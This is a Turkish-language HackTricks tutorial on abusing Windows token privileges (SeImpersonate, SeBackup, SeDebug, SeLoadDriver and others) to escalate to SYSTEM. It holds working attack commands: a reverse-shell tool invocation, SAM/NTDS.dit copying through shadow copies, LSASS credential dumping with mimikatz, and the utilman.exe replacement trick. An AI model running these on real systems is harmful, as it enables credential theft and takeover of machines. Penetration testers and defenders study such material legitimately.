# <span class="translation-source-anchor" id="abusing-tokens"></span>Tokenların Kötüye Kullanılması

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Tokenlar

**Windows Erişim Tokenlarının ne olduğunu bilmiyorsanız** , devam etmeden önce bu sayfayı okuyun:


{{#ref}}
access-tokens.md
{{#endref}}

**Elinizde bulunan tokenları kötüye kullanarak ayrıcalıkları yükseltebilirsiniz.**

### SeImpersonatePrivilege

Bu ayrıcalık, bir işlemin söz konusu tokena bir tanıtıcı elde edebilmesi durumunda tokenı taklit etmesine (ancak oluşturamamasına) olanak tanır. Ayrıcalıklı bir token, bir Windows hizmetinin (DCOM) bir açıktan yararlanma aracına karşı NTLM kimlik doğrulaması yapması sağlanarak elde edilebilir, böylece SYSTEM ayrıcalıklarıyla bir işlem yürütülebilir.<sup>[[2]](#references)</sup> Bu yöntem, [JuicyPotato](https://github.com/ohpe/juicy-potato) gibi araçlarla kullanılabilir; [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (WinRM'nin devre dışı olmasını gerektirir), [SweetPotato](https://github.com/CCob/SweetPotato) ve [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Yalnızca geri döngü arabiriminde çalışan bir web uygulaması, yerel bir kullanıcının daha ayrıcalıklı bir kimlikle arayanın belirlediği URL'ye istek gönderen kimliği doğrulanmış bir uç noktaya erişebilmesi durumunda, ayrı bir zorlamaya yönelik ipucu olabilir. Uç noktanın yetkilendirme ve URL kısıtlamalarını, giden isteği yapan istemcinin gerçek kimliğini ve kimlik doğrulama davranışını, ayrıca bu istemcinin düşük ayrıcalıklı kullanıcının denetimindeki bir dinleyiciye erişip erişemediğini inceleyin. `SeImpersonatePrivilege`'ın etkin olması, bir IIS dinleyicisi veya tek başına bir URL getirme parametresi, ayrıcalıklı bir tokenın ya da ayrıcalık yükseltme yolunun varlığını kanıtlamaz. Bu incelemeyi pasif tutun; sayım sırasında zorlama istekleri göndermeyin. Microsoft'un [istemci kimliğine bürünme](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) ve [IIS uygulama havuzu kimliği](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) belgelerine bakın.

Güncel operatör notları:

- **JuicyPotato artık eski bir araçtır**: Windows 10 1809+/Server 2019+ sürümlerinde, hâlâ erişilebilir olan RPC/COM arayüzüne bağlı olarak **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato** veya **PrintSpoofer** tercih edilmelidir.
- **`LOCAL SERVICE`** veya **`NETWORK SERVICE`** olarak çalışan bir hizmeti ele geçirdiyseniz ve `whoami /priv` çıktısı `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` olmadan bir **filtrelenmiş token** gösteriyorsa, önce hesabın **varsayılan ayrıcalık kümesini** geri kazanın (örneğin **FullPowers** ile), ardından Potato araç ailesini yeniden deneyin.<sup>[[3]](#references)</sup>
- Bazı yeni çatallar, operatörler açısından özgün araçlardan daha kullanışlıdır. Örneğin **SigmaPotato** , yansıtma/bellek içi yürütme ve modern Windows uyumluluğu sunarken **PrintNotifyPotato** , PrintNotify COM hizmetini kötüye kullanır ve klasik Spooler yolu devre dışı bırakıldığında genellikle işe yarar.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Bu, **SeImpersonatePrivilege**'a çok benzer; ayrıcalıklı bir token elde etmek için **aynı yöntemi** kullanır.\
Ardından bu ayrıcalık, yeni veya askıya alınmış bir işleme **birincil token atamaya** olanak tanır. Ayrıcalıklı taklit tokenıyla birincil token türetebilirsiniz (DuplicateTokenEx).\
Bu belirteçle 'CreateProcessAsUser' kullanarak **yeni bir işlem** oluşturabilir veya bir işlemi askıya alınmış durumda oluşturup **belirteci ayarlayabilirsiniz** (genel olarak, çalışan bir işlemin birincil belirtecini değiştiremezsiniz).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Bu belirteci etkinleştirdiyseniz, kimlik bilgilerini bilmeden başka herhangi bir kullanıcı için bir **taklit belirteci** almak üzere **KERB_S4U_LOGON** kullanabilir, belirtece isteğe bağlı bir grup (yöneticiler) **ekleyebilirsiniz** , belirtecin **bütünlük düzeyini** "**orta**" olarak ayarlayabilir ve bu belirteci **geçerli iş parçacığına** atayabilirsiniz (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Bu ayrıcalık, sistemin herhangi bir dosyaya **tüm okuma erişimi denetimini vermesini** sağlar (yalnızca okuma işlemleriyle sınırlıdır). Kayıt defterinden yerel Administrator hesaplarının **parola karmalarını okumak** için kullanılır. Ardından, karma ile "**psexec**" veya "**wmiexec**" gibi araçlar kullanılabilir (Pass-the-Hash tekniği). Ancak bu teknik iki durumda başarısız olur: Local Administrator hesabı devre dışı bırakıldığında veya uzaktan bağlanan Local Administrator hesaplarının yönetici haklarını kaldıran bir ilke yürürlükte olduğunda.<sup>[[2]](#references)</sup>\
Uygulamada, genellikle yerleşik en güvenilir iş akışı **VSS + `robocopy /b`** şeklindedir: bir gölge kopya oluşturup kullanıma açın, ardından `SAM`/`SYSTEM` veya `NTDS.dit` dosyasını **yedekleme modunda** kopyalayın; bu, dosya ACL'lerini atlar.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Bu ayrıcalığı şu yöntemlerle **kötüye kullanabilirsiniz** :

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec) üzerinden **IppSec** 'i takip ederek
- Ya da şu kaynağın **Backup Operators ile ayrıcalıkları yükseltme** bölümünde açıklandığı gibi:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Bu ayrıcalık, dosyanın Erişim Denetim Listesi'nden (ACL) bağımsız olarak herhangi bir sistem dosyasına **yazma erişimi** sağlar. Diğer tekniklerin yanı sıra **hizmetleri değiştirme**, DLL Hijacking gerçekleştirme ve Image File Execution Options aracılığıyla **hata ayıklayıcılar** ayarlama gibi çok sayıda ayrıcalık yükseltme olanağını mümkün kılar.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege, özellikle kullanıcının belirteçleri taklit etme yeteneği olduğunda, ancak SeImpersonatePrivilege bulunmadığında da yararlı olan güçlü bir izindir. Bu yetenek, aynı kullanıcıyı temsil eden ve bütünlük düzeyi geçerli işlemin düzeyini aşmayan bir belirteci taklit edebilme olanağına bağlıdır.<sup>[[2]](#references)</sup>

**Önemli Noktalar:**

- **SeImpersonatePrivilege Olmadan Taklit:** Belirli koşullar altında belirteçleri taklit ederek EoP için SeCreateTokenPrivilege'den yararlanmak mümkündür.
- **Belirteç Taklidi Koşulları:** Taklidin başarılı olması için hedef belirteç aynı kullanıcıya ait olmalı ve bütünlük düzeyi, taklidi gerçekleştiren işlemin bütünlük düzeyine eşit veya ondan düşük olmalıdır.
- **Taklit Belirteçlerinin Oluşturulması ve Değiştirilmesi:** Kullanıcılar bir taklit belirteci oluşturabilir ve bu belirtece ayrıcalıklı bir grubun SID'sini (Güvenlik Tanımlayıcısı) ekleyerek belirteci güçlendirebilir.

### SeLoadDriverPrivilege

Bu ayrıcalık, belirli `ImagePath` ve `Type` değerleriyle bir kayıt defteri girdisi oluşturarak bir işlemin **aygıt sürücülerini yükleyip kaldırmasına** olanak tanır. `HKLM` (HKEY_LOCAL_MACHINE) üzerine doğrudan yazma erişimi kısıtlandığından, bunun yerine `HKCU` (HKEY_CURRENT_USER) kullanılabilir. Ancak, `HKCU` girdisinin çekirdek tarafından sürücü yapılandırması olarak tanınması için belirli bir yol gerekir.<sup>[[2]](#references)</sup>

Günümüzdeki saldırı amaçlı kullanımlarda genellikle **BYOVD** (kendi savunmasız sürücünü getir) yöntemi tercih edilir: **imzalı ancak savunmasız** bir çekirdek sürücüsü yüklenir ve ardından korumaları devre dışı bırakmak ya da çekirdek kodu yürütmeye geçmek için sürücünün IOCTL'leri kullanılır. Windows 11/Server'ın güncel derlemelerinde **Microsoft savunmasız sürücü engelleme listesi** ve/veya **HVCI/Bellek Bütünlüğü** özelliklerinin eski ve herkese açık saldırı zincirlerini sıklıkla bozduğunu unutmayın; bu nedenle `szkg64.sys` tarzı klasik örnekler artık her durumda güvenilir değildir.

Bu yol `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` şeklindedir; burada `<RID>` geçerli kullanıcının Göreli Tanımlayıcısıdır. `HKCU` içinde bu yolun tamamı oluşturulmalı ve iki değer ayarlanmalıdır:<sup>[[2]](#references)</sup>

- Yürütülecek ikili dosyanın yolu olan `ImagePath`
- `Type`, değeri `SERVICE_KERNEL_DRIVER` (`0x00000001`) olacak şekilde.

**İzlenecek adımlar:**

1. Yazma erişimi kısıtlı olduğundan `HKLM` yerine `HKCU`'ya erişin.
2. Geçerli kullanıcının Göreli Tanımlayıcısını temsil eden `<RID>` ile birlikte, `HKCU` içinde `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` yolunu oluşturun.
3. `ImagePath` değerini ikili dosyanın yürütme yoluna ayarlayın.
4. `Type` değerini `SERVICE_KERNEL_DRIVER` (`0x00000001`) olarak ayarlayın.

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Bu ayrıcalığı kötüye kullanmanın diğer yolları: [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Bu, **SeRestorePrivilege**'e benzer. Temel işlevi, WRITE_OWNER erişim hakları sağlayarak açıkça ayrıcalıklı erişim gereksinimini aşmak suretiyle bir sürecin **bir nesnenin sahipliğini üstlenmesine** olanak tanır. İşlem, önce yazma amacıyla hedeflenen kayıt defteri anahtarının sahipliğini almaktan, ardından yazma işlemlerini etkinleştirmek için DACL'yi değiştirmekten oluşur.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Bu ayrıcalık, belleği okuma ve belleğe yazma da dahil olmak üzere **diğer süreçlerde hata ayıklamaya** izin verir. Çoğu antivirüs ve ana bilgisayar saldırı önleme çözümünü atlatabilen çeşitli bellek enjeksiyonu yöntemleri bu ayrıcalıkla kullanılabilir.<sup>[[2]](#references)</sup>

Modern Windows'ta `SeDebugPrivilege`'in genellikle **korumasız SYSTEM süreçlerini** açmaya ve belirteçlerini çoğaltmaya yeteceğini, ancak **LSASS**'e erişebileceğinizin **garantisi** olmadığını unutmayın. **RunAsPPL / LSA Koruması** etkinse, `SeDebugPrivilege` mevcut olsa bile korumasız süreçler LSASS'i okuyamaz veya LSASS'e kod enjekte edemez. Bu durumda, `procdump`'ın çalışacağını varsaymak yerine başka bir PPL olmayan SYSTEM sürecinden belirteç alın ya da bir PPL atlatma yöntemi/BYOVD ile zincirleme yapın. `SeDebugPrivilege` + `SeImpersonatePrivilege` kullanarak belirtecin tamamının kopyalandığı bir örnek için [bu sayfaya](sedebug-+-seimpersonate-copy-token.md) bakın.

#### <span class="translation-source-anchor" id="dump-memory"></span>Belleği döküm olarak al

Bir sürecin **belleğini yakalamak** için [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) içindeki [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)'ı kullanabilirsiniz. Özellikle bu durum, kullanıcı sisteme başarıyla giriş yaptıktan sonra kullanıcı kimlik bilgilerini depolamaktan sorumlu olan **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** işlemi için geçerli olabilir, kullanıcı sisteme başarıyla giriş yaptıktan sonra kullanıcı kimlik bilgilerini depolamaktan sorumludur.

Parolaları elde etmek için bu dökümü daha sonra mimikatz ile yükleyebilirsiniz:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Önceden kaydedilmiş, okunabilir bir LSASS dökümü; mevcut hesabın canlı, korumalı işlemi yakalama izni olmadan da kullanılabilir durumda olabilir. Bir döküm dosyasını veya benzer adlı bir arşivi yalnızca ipucu olarak değerlendirin: erişimi ve içeriği doğrulayın, ardından kurtarılan kimlik bilgilerinin hâlâ geçerli olup olmadığını ve daha yüksek ayrıcalıklı bir bağlam sağlayıp sağlamadığını değerlendirin. Dosya adları tek başına bir arşivin döküm içerdiğini veya kimlik bilgilerinin yeniden kullanılabileceğini kanıtlamaz.

#### <span class="translation-source-anchor" id="rce"></span>Uzaktan kod yürütme

Bir `NT SYSTEM` kabuğu edinmek istiyorsanız şunları kullanabilirsiniz:

- [**SeDebugPrivilege-Exploit (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (PowerShell betiği)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Bu hak (Birim bakım görevlerini gerçekleştirme), ayrıcalıklı birim işlemlerini destekleyebilir; ancak tek başına okunabilir bir ham birim tanıtıcısını veya rastgele dosyalara erişimi garanti etmez. Aygıt ACL'leri, belirteç durumu, Windows sürümü ve istenen işlem yine de önemlidir. İzin verilen bir birim denetimi işlemi bunun yerine dosya sistemi ACL'lerini değiştirebilir; bu, değişiklik yapan ve potansiyel olarak tüm birimi etkileyen bir işlemdir. Bir CA ana makinesinde sertifika kötüye kullanımı, kullanılabilir özel anahtar materyaline erişim de gerektirir; EFS korumalı dosyalar içinse hâlâ yetkili bir şifre çözme veya kurtarma anahtarı gerekir. Ayrıntılı önkoşullara aşağıdan bakın.<sup>[[5]](#references)</sup>

Ayrıntılı teknikleri ve azaltma yöntemlerini inceleyin:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Ayrıcalıkları denetleyin

```
whoami /priv
```

**Devre dışı olarak görünen belirteçler** genellikle etkinleştirilebilir; bu nedenle çoğu zaman hem _Etkin_ hem de _Devre dışı_ ayrıcalıklardan yararlanabilirsiniz.

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Tüm belirteçleri etkinleştirme

Devre dışı ayrıcalıklarınız varsa tüm belirteçleri etkinleştirmek için [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) betiğini kullanabilirsiniz:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Ya da bu [**gönderide**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) yer alan **betiği** kullanabilirsiniz.

## <span class="translation-source-anchor" id="table"></span>Tablo

Tam belirteç ayrıcalıkları kılavuzu [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin) adresinde; aşağıdaki özet yalnızca bu ayrıcalığı kötüye kullanarak yönetici oturumu edinmenin veya hassas dosyaları okumanın doğrudan yollarını listeler.<sup>[[1]](#references)</sup>

| Ayrıcalık                  | Etki      | Araç                    | Çalıştırma yolu                                                                                                                                                                                                                                                                                                                                     | Açıklamalar                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Yönetici**_ | Üçüncü taraf aracı          | _“Bu, kullanıcının belirteçleri taklit etmesine ve potato.exe, rottenpotato.exe ve juicypotato.exe gibi araçları kullanarak nt system ayrıcalıklarını yükseltmesine olanak tanır.”_                                                                                                                                                                                                      | Güncelleme için [Aurélien Chalot](https://twitter.com/Defte_)'ya teşekkürler. Yakında bunu daha çok tarif tarzında yeniden ifade etmeye çalışacağım.                                                                                                                                                                                         |
| **`SeBackup`**             | **Tehdit**  | _**Yerleşik komutlar**_ | `robocopy /b` veya SeBackup'ı destekleyen özel kopyalama yardımcılarıyla hassas dosyaları okuyun.                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` ve bazen `%WINDIR%\MEMORY.DMP` için idealdir.<br><br>- `robocopy` kullanışlıdır; ancak özel SeBackup cmdlet'leri/API'leri kilitli veya açık dosyalar için genellikle daha esnektir.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Yönetici**_ | Üçüncü taraf aracı          | `NtCreateToken` ile yerel yönetici hakları içeren, istenen herhangi bir belirteci oluşturun.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Yönetici**_ | **PowerShell**          | Bir **PPL olmayan** SYSTEM belirtecini çoğaltın veya korumasız bir işlemden belleği dökümleyin.                                                                                                                                                                                                                                                                 | <p>RunAsPPL/LSA Koruması etkinse LSASS dökümü almak genellikle engellenir.</p><p>Betik [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1) adresinde bulunabilir.</p>                                                                                                               |
| **`SeImpersonate`**        | _**Yönetici**_ | Üçüncü taraf aracı          | SYSTEM işlemi başlatmak için **Potato ailesini** / adlandırılmış kanal taklidini kullanın (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` vb.).                                                                                                                                                                                    | <p>En çok, IIS APPPOOL, MSSQL, zamanlanmış görevler gibi hizmet hesaplarından veya zaten `SeImpersonatePrivilege` ayrıcalığına sahip herhangi bir bağlamdan yararlanılır.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Yönetici**_ | Üçüncü taraf aracı          | <p>1. İmzalı ancak güvenlik açığı bulunan bir çekirdek sürücüsü yükleyin (BYOVD)<br>2. Çekirdek düzeyinde okuma/yazma erişimi elde etmek, güvenlik araçlarını devre dışı bırakmak veya SYSTEM ayrıcalıklarına yükselmek için sürücünün IOCTL'lerini kullanın<br><br>Alternatif olarak bu ayrıcalık, güvenlikle ilgili sürücüleri <code>fltMC</code> yerleşik komutunu, yani <code>fltMC sysmondrv</code></p> kullanarak kaldırmak için kullanılabilir.                     | <p><code>szkg64.sys</code> gibi eski ve kamuya açık sürücüler, modern Windows'ta güvenlik açığı bulunan sürücü engelleme listesi / HVCI nedeniyle giderek daha fazla engelleniyor.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Yönetici**_ | **PowerShell**          | <p>1. SeRestore ayrıcalığı etkin durumdayken PowerShell/ISE'yi başlatın.<br>2. Ayrıcalığı <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>) ile etkinleştirin.<br>3. utilman.exe dosyasını utilman.old olarak yeniden adlandırın<br>4. cmd.exe dosyasını utilman.exe olarak yeniden adlandırın<br>5. Konsolu kilitleyin ve Win+U tuşlarına basın</p> | <p>Saldırı bazı antivirüs yazılımları tarafından tespit edilebilir.</p><p>Alternatif yöntem, aynı ayrıcalığı kullanarak "Program Files" içinde depolanan hizmet ikililerini değiştirmeye dayanır</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Yönetici**_ | _**Yerleşik komutlar**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe dosyasını utilman.exe olarak yeniden adlandırın<br>4. Konsolu kilitleyin ve Win+U tuşlarına basın</p>                                                                                                                                       | <p>Saldırı bazı antivirüs yazılımları tarafından tespit edilebilir.</p><p>Alternatif yöntem, aynı ayrıcalığı kullanarak "Program Files" içinde depolanan hizmet ikililerini değiştirmeye dayanır.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Yönetici**_ | Üçüncü taraf aracı          | <p>Yerel yönetici haklarını içerecek şekilde belirteçleri değiştirin. SeImpersonate gerekebilir.</p><p>Doğrulanması gerekiyor.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [gtworek/Priv2Admin - Windows ayrıcalıklarından yönetici erişimine giden istismar yolları](https://github.com/gtworek/Priv2Admin)
- [2] [LPE için belirteç ayrıcalıklarını kötüye kullanma](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Ayrıcalıklarımı Geri Ver! Lütfen?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` yedekleme modu, dosya/klasör ACL denetimlerini atlar)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Birim bakım görevlerini gerçekleştirme (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA anahtarının dışarı aktarılması → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
